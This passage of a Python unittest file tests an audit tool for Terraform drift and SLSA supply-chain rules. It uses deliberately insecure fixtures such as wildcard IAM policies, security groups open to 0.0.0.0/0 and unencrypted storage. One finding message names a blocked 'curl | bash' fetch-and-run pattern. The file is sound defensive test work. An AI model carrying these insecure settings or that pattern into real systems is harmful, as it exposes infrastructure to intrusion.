        st["backend"] = {"type": "gcs", "config": {"encrypt": True, "state_locking": False}}
        self.assertIn("TFDRIFT-003", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_004_iam_role_policy_iam_wildcard(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {"type": "aws_iam_role_policy", "name": "r", "instances": [{"attributes": {"policy": json.dumps({"Statement": [{"Effect": "Allow", "Action": ["iam:*"], "Resource": "*"}]})}}]}
        )
        self.assertIn("TFDRIFT-004", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_005_live_snapshot_matched_by_resource_id(self) -> None:
        st = _hardened_tfstate()
        st["live_snapshot"] = {"resources": {"unknown_addr": {"id": "db-1", "storage_encrypted": False}}}
        rids = _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME))
        self.assertIn("TFDRIFT-005", rids)
        self.assertNotIn("TFDRIFT-015", rids)

    def test_tfdrift_006_hcl_public_access_block_false(self) -> None:
        hcl = 'resource "aws_s3_bucket_public_access_block" "p" { block_public_acls = true block_public_policy = true ignore_public_acls = false restrict_public_buckets = true }'
        self.assertIn("TFDRIFT-006", _rule_ids(tf_mod.audit_hcl_source(hcl, "pab.tf")))

    def test_tfdrift_007_sg_all_protocols_minus_one(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {"type": "aws_security_group", "name": "all", "instances": [{"attributes": {"ingress": [{"from_port": 0, "to_port": 0, "protocol": "-1", "cidr_blocks": ["0.0.0.0/0"]}]}}]}
        )
        self.assertIn("TFDRIFT-007", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_007_sg_port_range_covering_redis_6379(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {"type": "aws_security_group", "name": "range", "instances": [{"attributes": {"ingress": [{"from_port": 6000, "to_port": 7000, "protocol": "tcp", "cidr_blocks": ["0.0.0.0/0"]}]}}]}
        )
        self.assertIn("TFDRIFT-007", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_008_wildcard_provider_version_hcl(self) -> None:
        hcl = '''terraform {
  required_version = ">= 1.8.0"
  required_providers {
    google = {
      source  = "hashicorp/google"
      version = "*"
    }
  }
}'''
        self.assertIn("TFDRIFT-008", _rule_ids(tf_mod.audit_hcl_source(hcl, "v.tf")))

    def test_tfdrift_010_gcp_kms_missing_rotation_period(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append({"type": "google_kms_crypto_key", "name": "k", "instances": [{"attributes": {"name": "k1"}}]})
        self.assertIn("TFDRIFT-010", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_011_missing_lineage_uuid(self) -> None:
        st = _hardened_tfstate()
        st["lineage"] = ""
        self.assertIn("TFDRIFT-011", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_012_destructive_delete_kms_key_plan(self) -> None:
        plan = {
            "format_version": "1.2",
            "terraform_version": "1.9.0",
            "resource_changes": [{"address": "aws_kms_key.root", "type": "aws_kms_key", "change": {"actions": ["delete"], "after": None}}],
        }
        self.assertIn("TFDRIFT-012", _rule_ids(tf_mod.audit_tfplan_payload(plan, "p.json")))

    def test_tfdrift_013_local_backend_in_state_envelope(self) -> None:
        st = _hardened_tfstate()
        st["backend"] = {"type": "local", "config": {}}
        self.assertIn("TFDRIFT-013", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_016_rds_cluster_unencrypted_state(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append({"type": "aws_rds_cluster", "name": "aurora", "instances": [{"attributes": {"storage_encrypted": False}}]})
        self.assertIn("TFDRIFT-016", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_016_s3_explicit_sse_false(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append({"type": "aws_s3_bucket", "name": "raw", "instances": [{"attributes": {"acl": "private", "server_side_encryption_enabled": False}}]})
        self.assertIn("TFDRIFT-016", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_017_plan_legacy_version_1_3(self) -> None:
        plan = {"format_version": "1.1", "terraform_version": "1.3.7", "resource_changes": []}
        self.assertIn("TFDRIFT-017", _rule_ids(tf_mod.audit_tfplan_payload(plan, "p.json")))

    def test_tfdrift_018_cross_account_with_org_id_allowed(self) -> None:
        st = _hardened_tfstate()
        st["resources"].append(
            {
                "type": "aws_iam_role",
                "name": "org_role",
                "instances": [
                    {
                        "attributes": {
                            "assume_role_policy": json.dumps(
                                {
                                    "Statement": [
                                        {
                                            "Effect": "Allow",
                                            "Principal": {"AWS": "arn:aws:iam::555566667777:root"},
                                            "Condition": {"StringEquals": {"aws:PrincipalOrgID": "o-1234567890"}},
                                        }
                                    ]
                                }
                            )
                        }
                    }
                ],
            }
        )
        self.assertNotIn("TFDRIFT-018", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_tfdrift_019_s3_bucket_missing_prevent_destroy(self) -> None:
        hcl = 'resource "aws_s3_bucket" "audit_logs" { bucket = "corp-audit" }'
        self.assertIn("TFDRIFT-019", _rule_ids(tf_mod.audit_hcl_source(hcl, "s3.tf")))

    def test_tfdrift_020_explicit_age_hours_over_sla(self) -> None:
        st = _hardened_tfstate()
        st["state_snapshot_age_hours"] = 200
        self.assertIn("TFDRIFT-020", _rule_ids(tf_mod.audit_tfstate_payload(st, "s.tfstate", reference_time=REF_TIME)))

    def test_slsa_001_missing_subject_array(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["subject"] = []
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-001", _rule_ids(f))

    def test_slsa_003_classify_level_0_wrong_type(self) -> None:
        self.assertEqual(slsa_mod.classify_slsa_build_level({"_type": "wrong"}), 0)

    def test_slsa_003_classify_level_2_hosted_signed_no_deps(self) -> None:
        stmt = json.loads(base64.b64decode(_hardened_slsa_bundle()["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["buildDefinition"]["resolvedDependencies"] = []
        self.assertEqual(slsa_mod.classify_slsa_build_level(stmt, signed=True, isolated_ephemeral=True), 2)

    def test_slsa_004_missing_at_sign_in_uses(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    steps:\n      - uses: actions/checkout\n"
        self.assertIn("SLSA-004", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_005_workflow_docker_action_missing_digest(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    steps:\n      - uses: docker://alpine:3.20\n"
        self.assertIn("SLSA-005", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_005_dockerfile_platform_flag_pinned_passes(self) -> None:
        df = f"FROM --platform=linux/amd64 debian@sha256:{SAMPLE_SHA256_A}\n"
        self.assertEqual(slsa_mod.audit_dockerfile(df, "Dockerfile"), [])

    def test_slsa_006_gitlab_oidc_issuer_trusted(self) -> None:
        b = _hardened_slsa_bundle()
        b["verificationMaterial"]["certificate"]["oidc_issuer"] = "https://gitlab.com"
        b["verificationMaterial"]["certificate"]["san"] = "https://gitlab.com/corp/api//.gitlab-ci.yml@refs/heads/main"
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertNotIn("SLSA-006", _rule_ids(f))

    def test_slsa_007_rekor_inclusion_promise_accepted(self) -> None:
        b = _hardened_slsa_bundle()
        b["verificationMaterial"]["tlogEntries"] = [
            {"logIndex": 1234, "integratedTime": "2026-06-10T09:08:15Z", "inclusionPromise": {"signedEntryTimestamp": "abc"}}
        ]
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertNotIn("SLSA-007", _rule_ids(f))

    def test_slsa_008_hermetic_false_flag(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["buildDefinition"]["internalParameters"]["hermetic"] = False
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-008", _rule_ids(f))

    def test_slsa_009_release_tag_ref_allowed(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["buildDefinition"]["externalParameters"]["workflow"]["ref"] = "refs/tags/v2.4.1"
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertNotIn("SLSA-009", _rule_ids(f))

    def test_slsa_012_cyclonedx_empty_components(self) -> None:
        sbom = _hardened_sbom_cdx()
        sbom["components"] = []
        self.assertIn("SLSA-012", _rule_ids(slsa_mod.audit_sbom_payload(sbom, "sbom.json")))

    def test_slsa_013_sspl_license_expression_blocked(self) -> None:
        sbom = _hardened_sbom_cdx()
        sbom["components"][0]["licenses"] = [{"expression": "SSPL-1.0"}]
        self.assertIn("SLSA-013", _rule_ids(slsa_mod.audit_sbom_payload(sbom, "sbom.json")))

    def test_slsa_014_fixed_cve_ignored(self) -> None:
        sla = {
            "evaluation_time": "2026-06-15T12:00:00Z",
            "vulnerabilities": [{"id": "CVE-2025-1111", "severity": "CRITICAL", "status": "fixed", "detected_at": "2025-01-01T00:00:00Z"}],
        }
        self.assertNotIn("SLSA-014", _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json")))

    def test_slsa_014_medium_cve_over_90d_breach(self) -> None:
        sla = {
            "evaluation_time": "2026-06-15T12:00:00Z",
            "vulnerabilities": [{"id": "CVE-2026-2222", "severity": "MEDIUM", "detected_at": "2026-02-01T00:00:00Z"}],
        }
        self.assertIn("SLSA-014", _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json")))

    def test_slsa_015_vex_fixed_status_suppresses_cve(self) -> None:
        sla = {
            "evaluation_time": "2026-06-15T12:00:00Z",
            "vulnerabilities": [{"id": "CVE-2026-5555", "severity": "CRITICAL", "detected_at": "2026-01-01T00:00:00Z"}],
            "vex_statements": [{"cve_id": "CVE-2026-5555", "status": "fixed"}],
        }
        self.assertEqual(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json"), [])

    def test_slsa_016_single_build_entry_no_false_positive(self) -> None:
        sla = {"reproducible_builds": [{"source_commit": SAMPLE_SHA1_40, "artifact": "api", "sha256": SAMPLE_SHA256_A}]}
        self.assertEqual(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json"), [])

    def test_slsa_017_pip_with_require_hashes_passes(self) -> None:
        yml = "permissions: read-all\njobs:\n  b:\n    steps:\n      - run: pip install --require-hashes -r requirements.lock\n"
        self.assertNotIn("SLSA-017", _rule_ids(slsa_mod.audit_github_workflow_yaml(yml, "ci.yml")))

    def test_slsa_017_empty_resolved_dependencies_list_flagged(self) -> None:
        b = _hardened_slsa_bundle()
        stmt = json.loads(base64.b64decode(b["dsseEnvelope"]["payload"]).decode("utf-8"))
        stmt["predicate"]["buildDefinition"]["resolvedDependencies"] = []
        b["dsseEnvelope"]["payload"] = base64.b64encode(json.dumps(stmt).encode()).decode()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertIn("SLSA-017", _rule_ids(f))

    def test_slsa_019_matching_deployment_digest_passes(self) -> None:
        b = _hardened_slsa_bundle()
        b["deployment_manifest"]["deployed_sha256"] = SAMPLE_SHA256_A.upper()
        f, _ = slsa_mod.audit_slsa_provenance(b, "att.json", reference_time=REF_TIME)
        self.assertNotIn("SLSA-019", _rule_ids(f))

    def test_slsa_020_exact_365_day_retention_passes(self) -> None:
        sla = _hardened_sla_bundle()
        sla["sla_governance"]["attestation_retention_days"] = 365
        self.assertNotIn("SLSA-020", _rule_ids(slsa_mod.audit_vex_and_cve_sla(sla, "sla.json")))

    def test_tfslsa_x03_no_trigger_without_left_pillar(self) -> None:
        self.assertEqual(gate_cli.evaluate_compound_correlations([], [{"rule_id": "SLSA-014"}], "r"), [])

    def test_tfslsa_x04_no_trigger_without_right_pillar(self) -> None:
        self.assertEqual(gate_cli.evaluate_compound_correlations([{"rule_id": "TFDRIFT-012"}], [], "r"), [])

    def test_tfslsa_x05_no_trigger_on_unrelated_rules(self) -> None:
        self.assertEqual(gate_cli.evaluate_compound_correlations([{"rule_id": "TFDRIFT-001"}], [{"rule_id": "SLSA-014"}], "r"), [])

    def test_markdown_summary_escapes_pipe_characters(self) -> None:
        rep = {
            "target": "repo",
            "total_findings": 1,
            "severity_counts": {"CRITICAL": 0, "HIGH": 1, "MEDIUM": 0, "LOW": 0, "INFO": 0},
            "summary": {"overall_risk_score": 15, "observed_min_slsa_level": 2},
            "integrity_sha256": SAMPLE_SHA256_A,
            "compound_findings": [],
            "all_findings": [
                {"rule_id": "SLSA-008", "pillar": "SLSA", "severity": "HIGH", "resource": "ci.yml", "file_path": "ci.yml", "message": "curl | bash blocked"}
            ],
        }
        md = gate_cli.build_markdown_summary(rep, "HIGH", False)
        self.assertIn("curl \\| bash blocked", md)

    def test_risk_score_caps_at_100(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            (root / "bad.tf").write_text(
                "\n".join(f'resource "aws_s3_bucket_acl" "b{i}" {{ acl = "public-read" }}' for i in range(6)),
                encoding="utf-8",
            )
            rep = tf_mod.audit_target(root, reference_time=REF_TIME)
            self.assertEqual(rep["risk_score"], 100)

    def test_tf_directory_skips_dot_terraform_and_pycache(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            ignored = root / ".terraform"
            ignored.mkdir()
            (ignored / "bad.tf").write_text('resource "aws_s3_bucket_acl" "x" { acl = "public-read" }', encoding="utf-8")
            rep = tf_mod.audit_target(root, reference_time=REF_TIME)
            self.assertEqual(rep["total_findings"], 0)

    def test_slsa_directory_skips_git_folder(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            root = Path(td)
            ignored = root / ".git"
            ignored.mkdir()
            (ignored / "Dockerfile").write_text("FROM alpine:latest\n", encoding="utf-8")
            rep = slsa_mod.audit_target(root, reference_time=REF_TIME)
            self.assertEqual(rep["total_findings"], 0)

    def test_tf_deduplication_prevents_duplicate_identical_findings(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "dup.tf"
            p.write_text('terraform {\n  backend "local" {}\n}\n', encoding="utf-8")
            rep = tf_mod.audit_target(p, reference_time=REF_TIME)
            rids = [f["rule_id"] for f in rep["findings"]]
            self.assertEqual(rids.count("TFDRIFT-013"), 1)

    def test_slsa_non_workflow_yaml_ignored(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "config.yaml"
            p.write_text("service:\n  name: billing\n  port: 8080\n", encoding="utf-8")
            rep = slsa_mod.audit_target(p, reference_time=REF_TIME)
            self.assertEqual(rep["total_findings"], 0)

    def test_tf_unreadable_non_tf_extension_ignored(self) -> None:
        with tempfile.TemporaryDirectory() as td:
            p = Path(td) / "README.txt"
            p.write_text("AKIA" + "IOSFODNN7EXAMPLE", encoding="utf-8")
            rep = tf_mod.audit_target(p, reference_time=REF_TIME)
            self.assertEqual(rep["total_findings"], 0)

    def test_sarif_companions_tags_present(self) -> None:
        rep = gate_cli.run_unified_audit(SUITE_DIR, reference_time=REF_TIME)
        sarif = gate_cli.build_sarif_210(rep)
        rules = {r["id"]: r for r in sarif["runs"][0]["tool"]["driver"]["rules"]}
        self.assertIn("LS-85", rules["TFDRIFT-001"]["properties"]["tags"])
        self.assertIn("tool_165", rules["TFDRIFT-001"]["properties"]["tags"])
        self.assertIn("LS-86", rules["SLSA-001"]["properties"]["tags"])
        self.assertIn("tool_166", rules["SLSA-001"]["properties"]["tags"])
        self.assertIn("compound-risk", rules["TFSLSA-X01"]["properties"]["tags"])


if __name__ == "__main__":
    unittest.main()
